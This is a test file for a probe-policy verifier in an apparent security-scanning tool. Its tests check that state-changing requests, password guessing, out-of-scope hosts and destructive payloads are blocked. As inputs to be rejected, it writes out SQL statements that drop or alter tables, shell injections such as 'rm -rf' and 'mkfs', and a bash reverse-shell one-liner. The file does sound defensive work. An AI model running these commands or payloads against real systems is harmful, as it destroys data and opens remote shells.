import {
	describe,
	expect,
	it,
} from "bun:test";

import {
	type HttpRequestSpec,
	type TargetScope,
} from "@/types/index.ts";
import {
	assertProbePolicy,
	DestructivePayloadError,
	ProbePolicyError,
	ScopeViolationError,
} from "@/verifier/index.ts";



const scope: TargetScope = {
	rawTarget: "https://app.test",
	allowedHosts: ["app.test"],
	allowedCidrs: [],
	allowedPorts: [443],
	allowSubdomains: false,
};
const request: HttpRequestSpec = { method: "GET", url: "https://app.test/search?q=canary", headers: {} };



describe("unconditional probe policy", () => {
	it("allows benign read-only requests and ordinary search forms", () => {
		expect(assertProbePolicy(request, scope).hostname).toBe("app.test");
		expect(() => assertProbePolicy({ ...request, method: "POST", body: "q=difflux%22%27%3C%3E1" }, scope)).not.toThrow();
		expect(() => assertProbePolicy({ ...request, headers: { Authorization: "Bearer supplied-session" } }, scope)).not.toThrow();
	});

	it("blocks state-changing methods, endpoints, actions, and method overrides", () => {
		for (const method of ["PUT", "PATCH", "DELETE"] as const) {
			expect(() => assertProbePolicy({ ...request, method }, scope)).toThrow(ProbePolicyError);
		}
		expect(() => assertProbePolicy({ ...request, url: "https://app.test/%64elete/item" }, scope)).toThrow("state-mutating endpoint");
		expect(() => assertProbePolicy({ ...request, body: "{\"action\":\"update\"}" }, scope)).toThrow("state-mutating action");
		expect(() => assertProbePolicy({ ...request, headers: { "x-http-method-override": "DELETE" } }, scope)).toThrow("method override");
	});

	it("rejects credential attempts in URL, form, JSON, and nested JSON fields", () => {
		for (const body of ["username=demo&password=guess", "{\"pwd\":\"guess\"}", "{\"auth\":{\"password\":\"guess\"}}", "user[password]=guess"]) {
			expect(() => assertProbePolicy({ ...request, method: "POST", body }, scope)).toThrow("credential submission");
		}
		expect(() => assertProbePolicy({ ...request, url: `${request.url}&%70assword=guess` }, scope)).toThrow("credential submission");
	});

	it("inspects encoded SQL in URLs, JSON bodies, and header values", () => {
		expect(() => assertProbePolicy({ ...request, url: `${request.url}%3BUPDATE%20items%20SET%20value=1` }, scope)).toThrow(DestructivePayloadError);
		expect(() => assertProbePolicy({ ...request, method: "POST", body: "{\"q\":\"\\u0044ROP TABLE items\"}" }, scope)).toThrow(DestructivePayloadError);
		expect(() => assertProbePolicy({ ...request, headers: { "X-Probe": "DELETE FROM items" } }, scope)).toThrow(DestructivePayloadError);
		expect(() => assertProbePolicy({ ...request, url: `${request.url}%3BTRUNCATE%20TABLE%20items` }, scope)).toThrow(DestructivePayloadError);
	});

	it("blocks destructive OS commands and reverse-shell payloads across URL and body", () => {
		for (const payload of ["; rm -rf /tmp/a", "&& shutdown -h now", "| mkfs.ext4 /dev/sda", "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"]) {
			expect(() => assertProbePolicy({ ...request, url: `${request.url}&cmd=${encodeURIComponent(payload)}` }, scope)).toThrow(DestructivePayloadError);
			expect(() => assertProbePolicy({ ...request, method: "POST", body: `cmd=${encodeURIComponent(payload)}` }, scope)).toThrow(DestructivePayloadError);
		}
	});

	it("retains host, port, protocol, and embedded-credential scope checks", () => {
		for (const url of ["https://outside.test", "https://app.test:8443", "ftp://app.test", "https://user:pass@app.test"]) {
			expect(() => assertProbePolicy({ ...request, url }, scope)).toThrow(ScopeViolationError);
		}
	});
});
